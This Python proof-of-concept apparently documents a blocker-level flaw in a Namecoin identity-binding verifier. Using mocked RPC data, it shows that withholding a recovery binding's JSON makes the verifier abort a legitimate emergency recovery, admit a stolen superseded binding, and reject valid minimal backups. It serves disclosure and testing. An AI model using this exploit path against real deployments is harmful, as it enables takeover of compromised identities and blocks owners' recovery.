#!/usr/bin/env python3
"""
PoC B-07 [BLOCKER]: Unspent Self-Funded 0x0c Recovery B_2 Causes Compromised B_1
Resurrection (Emergency Recovery Bypass) & Permanent Brick of Minimal {origin/1, B_3} Backups.

Root causes:
  1. tools/nc_rpc_adapter.py:1603-1641: When OP_NAME_FIRSTUPDATE (pos == 0) is unspent and
     self-funded (its vin spends a SegWit NAME_NEW with matching trailing_script_pubkey),
     ColdNamecoinObserver inspects vin_f["txinwitness"] to set firstupdate_self_funded = True
     yet NEVER extracts owner_policy from that witness, leaving
     owner_policy = {"kind": "unknown_unspent_spk", "spk_hex": ...} whenever the off-chain
     binding JSON is absent from wire_objects.
  2. tools/seallink_verifier.py:2991 (_parse_update_value_jcs_only) calls
     sl.compile_script_policy(upd["owner_policy"]) which raises ValueError on
     "unknown_unspent_spk" and returns (None, "CHAIN_SCRIPT_UNSUPPORTED").
  3. tools/seallink_verifier.py:6352-6364 (_promote_pending_rec) treats ANY cfu_err as an
     invalid recovery candidate and calls _abort_rec_invalid() instead of failing closed
     ORIGIN_STATUS_INCOMPLETE on unknown_unspent_spk!

Consequences empirically proven below:
  - Part A (Live ColdNamecoinObserver): Proves unmodified ColdNamecoinObserver emits
    firstupdate_self_funded=True + owner_policy={"kind":"unknown_unspent_spk",...} for an
    unspent self-funded OP_NAME_FIRSTUPDATE even when wire_objects carries the active backup.
  - Part B (Emergency Recovery Bypass / Compromised B_1 Resurrection): After legitimate
    0x0c emergency recovery B_1 -> B_2 (unspent self-funded), an attacker holding stolen B_1
    withholds B_2 JSON -> ColdNamecoinObserver emits unknown_unspent_spk -> verifier silently
    aborts the confirmed matured 0x0c recovery as aborted_rec_invalid and ADMITS STOLEN B_1!
  - Part C (Minimal {origin/1, active B_3} Backup Brick): On a 2-hop recovery
    B_1 -> B_2 (unspent self-funded, no B_2 JSON) -> B_3, the D20-DEC-8 minimal backup
    {origin/1, B_3} is permanently bricked with ORIGIN_BINDING_INVALID!

Runs with strict Draft 2020-12 JSON Schema validation against unmodified commit e28f381.
"""
from __future__ import annotations

import copy
import hashlib
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import nc_rpc_adapter as nca  # noqa: E402
from _harness_s2 import (  # noqa: E402
    DER_SIG_ALL,
    GENESIS_MAIN,
    add_confirmed_tx,
    add_name_lineage,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    sl,
    spend_input_for_policy,
    sv,
)


def main() -> None:
    assert sv.jsonschema_available(), "jsonschema MUST be installed"
    env = build_autonomous_origin_env(tag="b07", recovery_delay=144, with_recovery=True)
    cv = env["cv"]
    v = env["v"]
    oid = env["oid"]
    k_b2 = kp("b07-b2")
    k_b3 = kp("b07-b3")
    both_pol = env["both_pol"]
    both_spk = env["both_spk"]

    # =========================================================================
    # PART A: Live ColdNamecoinObserver emits unknown_unspent_spk on unspent
    # self-funded SegWit OP_NAME_FIRSTUPDATE even though NAME_NEW witness has pk!
    # =========================================================================
    name_b2 = "id/b07-b2"
    rand_b = b"\x02" * 20
    name_hash = hashlib.new("ripemd160", hashlib.sha256(rand_b + name_b2.encode("utf-8")).digest()).digest()
    spk_name_new = bytes([0x51, 0x14]) + name_hash + bytes([0x6D]) + k_b2["spk"]
    val_b2 = sl.jcs_encode({"link": {"origin": oid}})
    spk_fu_b2 = sl.encode_name_output("NAME_FIRSTUPDATE", k_b2["spk"], name=name_b2.encode("utf-8"), rand=rand_b, value=val_b2)

    tx_new_id = h32("b07-b2-namenew")
    tx_fu_id = h32("b07-b2-reg")
    bh_10 = bh(748150)
    bh_20 = bh(748200)
    bh_tip = bh(750000)

    tx_new_rpc = {
        "txid": tx_new_id,
        "version": 0x7100,
        "blockhash": bh_10,
        "confirmations": 1851,
        "blocktime": cv["block_times"]["748150"],
        "vin": [{"txid": h32("coin"), "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": []}],
        "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": spk_name_new.hex()}}],
    }
    tx_fu_rpc = {
        "txid": tx_fu_id,
        "version": 0x7100,
        "blockhash": bh_20,
        "confirmations": 1801,
        "blocktime": cv["block_times"]["748200"],
        "vin": [
            {
                "txid": tx_new_id,
                "vout": 0,
                "scriptSig": {"hex": ""},
                "txinwitness": [DER_SIG_ALL, k_b2["cpk"]],
            }
        ],
        "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": spk_fu_b2.hex()}}],
    }

    def fake_rpc(method: str, *params):
        if method == "getblockchaininfo":
            return {
                "chain": "main",
                "blocks": 750000,
                "headers": 750000,
                "bestblockhash": bh_tip,
                "mediantime": cv["tip_median_time_past"],
                "initialblockdownload": False,
            }
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 750000}}
        if method == "getblockheader":
            h_map = {
                bh_10: (748150, cv["block_times"]["748150"]),
                bh_20: (748200, cv["block_times"]["748200"]),
                bh_tip: (750000, cv["tip_header_time"]),
            }
            hh, tt = h_map[params[0]]
            return {"hash": params[0], "height": hh, "time": tt, "mediantime": tt, "confirmations": 750001 - hh}
        if method == "getblockhash":
            return {0: GENESIS_MAIN, 748150: bh_10, 748200: bh_20, 750000: bh_tip}[params[0]]
        if method == "getrawtransaction":
            if params[0] == tx_new_id:
                return tx_new_rpc
            if params[0] == tx_fu_id:
                return tx_fu_rpc
            raise RuntimeError("error code: -5\nNo such mempool or blockchain transaction")
        if method == "name_history":
            if params[0] == name_b2:
                return [{"name": name_b2, "value": val_b2.decode(), "txid": tx_fu_id, "vout": 0, "height": 748200}]
            return []
        if method == "name_show":
            if params[0] == name_b2:
                return {"name": name_b2, "value": val_b2.decode(), "txid": tx_fu_id, "vout": 0, "height": 748200}
            raise RuntimeError("error code: -4\nname not found")
        if method == "gettxout":
            if params[0] == tx_fu_id and params[1] == 0:
                return {"bestblock": bh_tip, "confirmations": 1801, "value": 0.01, "scriptPubKey": {"hex": spk_fu_b2.hex()}}
            return None
        if method == "getrawmempool":
            return []
        raise RuntimeError(f"Unhandled RPC {method} {params}")

    obs = nca.ColdNamecoinObserver(fake_rpc, compare_rpcs=[("p1", fake_rpc)], network="main")
    # Pass B_1 bundle (simulating attacker presenting old {origin/1, B_1} without B_2 JSON)
    obs_cv = obs.build_chain_view(
        wire_objects=[env["origin_env"], env["b1_obj"]],
        extra_names=[name_b2],
        credible_utc_interval=(cv["now"] - 10, cv["now"] + 10),
    )
    u0_obs = obs_cv["names"][name_b2]["updates"][0]
    assert u0_obs["firstupdate_self_funded"] is True
    assert u0_obs["owner_policy"] == {"kind": "unknown_unspent_spk", "spk_hex": k_b2["spk_hex"]}
    print(
        f"[PART A — ADAPTER CONFIRMED] ColdNamecoinObserver emitted firstupdate_self_funded=True "
        f"with owner_policy={u0_obs['owner_policy']} despite NAME_NEW witness carrying B_2 pubkey."
    )

    # =========================================================================
    # PART B: 1-hop 0x0c Emergency Recovery B_1 -> B_2 (unspent self-funded):
    # Compromised B_1 attacker omits B_2 JSON -> verifier aborts 0x0c as
    # aborted_rec_invalid and ADMITS COMPROMISED SUPERSEDED B_1!
    # =========================================================================
    add_name_lineage(cv, name_b2, tx_fu_id, k_b2["owner_pol"], {"link": {"origin": oid}}, first_h=748200, self_funded=True)
    b2_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "recovery",
        "supersedes_binding_id": env["b1_id"],
        "name": name_b2,
        "registration": {"txid": tx_fu_id, "vout": 0},
        "owner_policy": k_b2["owner_pol"],
        "next_recovery_vout": 1,
        "next_recovery_policy": both_pol,
    }
    b2_id = sl.object_id(b2_obj)
    rec1_tx = h32("b07-rec1-tx")
    cv["txs"][env["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec1_tx
    add_confirmed_tx(
        cv,
        rec1_tx,
        748250,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv, env["rseal_tx"], 0, both_pol)],
        opreturn_hex=sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=tx_fu_id, reg_vout=0).hex(),
    )

    ob_b1_only = copy.deepcopy(env["ob"])
    ob_with_b2 = copy.deepcopy(env["ob"])
    ob_with_b2["recovery_bindings"] = [b2_obj]
    assert_chainview_schema_valid(cv)

    # NEGATIVE CONTROL B: When B_2 owner_policy is properly extracted from NAME_NEW witness:
    # - presenting {origin/1, B_2} ADMITs B_2 and rejects superseded B_1;
    # - presenting stale {origin/1, B_1} refuses ORIGIN_STATUS_INCOMPLETE (NEVER admits B_1!).
    st_neg_b2, err_neg_b2 = v.verify_origin_and_status(ob_with_b2, sv.ChainView(cv))
    assert err_neg_b2 is None and st_neg_b2 is not None and st_neg_b2["binding"]["name"] == name_b2 and st_neg_b2["binding"]["seq"] == 2
    st_neg_b1, err_neg_b1 = v.verify_origin_and_status(ob_b1_only, sv.ChainView(cv))
    assert st_neg_b1 is None and err_neg_b1 == "ORIGIN_STATUS_INCOMPLETE"
    print(
        f"[PART B — NEGATIVE CONTROL PASS] With B_2 policy extracted: B_2 ADMIT (seq=2); "
        f"stale B_1 bundle refused ({err_neg_b1})."
    )

    # POSITIVE EXPLOIT B: Exact ChainView emitted by ColdNamecoinObserver (unknown_unspent_spk on B_2)!
    cv_1hop_pos = copy.deepcopy(cv)
    cv_1hop_pos["names"][name_b2]["updates"][0]["owner_policy"] = copy.deepcopy(u0_obs["owner_policy"])
    assert_chainview_schema_valid(cv_1hop_pos)
    st_pos_b1, err_pos_b1 = v.verify_origin_and_status(ob_b1_only, sv.ChainView(cv_1hop_pos), assert_binding_id=env["b1_id"])
    assert err_pos_b1 is None and st_pos_b1 is not None, f"Expected compromised B_1 admission, got {(st_pos_b1, err_pos_b1)}"
    assert st_pos_b1["binding"]["name"] == "id/b07-b1" and st_pos_b1["binding"]["seq"] == 1
    assert st_pos_b1["recovery_events"][-1]["outcome"] == "aborted_rec_invalid"
    print(
        f"[PART B — POSITIVE EXPLOIT CONFIRMED] Legitimate matured 0x0c recovery B_1->B_2 silently aborted as "
        f"'aborted_rec_invalid'; COMPROMISED SUPERSEDED B_1 (seq=1) ADMITTED!"
    )

    # =========================================================================
    # PART C: 2-hop recovery B_1 -> B_2 (unspent self-funded, no B_2 JSON) -> B_3:
    # D20-DEC-8 minimal {origin/1, active B_3} backup PERMANENTLY BRICKED!
    # =========================================================================
    b3_reg_tx = h32("b07-b3-reg")
    add_name_lineage(cv, "id/b07-b3", b3_reg_tx, k_b3["owner_pol"], {"link": {"origin": oid}}, first_h=748500, self_funded=True)
    b3_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "origin_id": oid,
        "seq": 3,
        "binding_mode": "recovery",
        "supersedes_binding_id": b2_id,
        "name": "id/b07-b3",
        "registration": {"txid": b3_reg_tx, "vout": 0},
        "owner_policy": k_b3["owner_pol"],
        "next_recovery_vout": 1,
        "next_recovery_policy": both_pol,
    }
    b3_id = sl.object_id(b3_obj)
    rec2_tx = h32("b07-rec2-tx")
    cv["txs"][rec1_tx]["outputs"]["1"]["spent_by_txid"] = rec2_tx
    add_confirmed_tx(
        cv,
        rec2_tx,
        748550,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv, rec1_tx, 1, both_pol)],
        opreturn_hex=sl.encode_opreturn(0x0C, b3_id, reg_txid_hex=b3_reg_tx, reg_vout=0).hex(),
    )
    minimal_ob_b3 = {
        "origin": env["origin_env"],
        "origin_anchor_txid": env["ob"]["origin_anchor_txid"],
        "name_binding_txid": env["ob"]["name_binding_txid"],
        "recovery_bindings": [b3_obj],
    }
    assert_chainview_schema_valid(cv)

    # NEGATIVE CONTROL C: Known B_2 policy -> minimal {origin/1, B_3} backup ADMITs B_3 cleanly!
    st_neg_c, err_neg_c = v.verify_origin_and_status(minimal_ob_b3, sv.ChainView(cv))
    assert err_neg_c is None and st_neg_c is not None and st_neg_c["binding"]["name"] == "id/b07-b3" and st_neg_c["binding"]["seq"] == 3
    print(f"[PART C — NEGATIVE CONTROL PASS] Minimal {{origin/1, B_3}} backup ADMITs active B_3 (seq=3) when B_2 policy is extracted.")

    # POSITIVE EXPLOIT C: Adapter's unknown_unspent_spk on unspent intermediate B_2 bricks minimal {origin/1, B_3}!
    cv_2hop_pos = copy.deepcopy(cv)
    cv_2hop_pos["names"][name_b2]["updates"][0]["owner_policy"] = copy.deepcopy(u0_obs["owner_policy"])
    assert_chainview_schema_valid(cv_2hop_pos)
    st_pos_c, err_pos_c = v.verify_origin_and_status(minimal_ob_b3, sv.ChainView(cv_2hop_pos))
    assert st_pos_c is None and err_pos_c == "ORIGIN_BINDING_INVALID", f"Expected ORIGIN_BINDING_INVALID, got {(st_pos_c, err_pos_c)}"
    print(
        f"[PART C — POSITIVE EXPLOIT CONFIRMED] D20-DEC-8 minimal {{origin/1, active B_3}} backup "
        f"PERMANENTLY BRICKED ({err_pos_c}) when intermediate B_2 is unspent self-funded!"
    )
    print("ALL B-07 ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
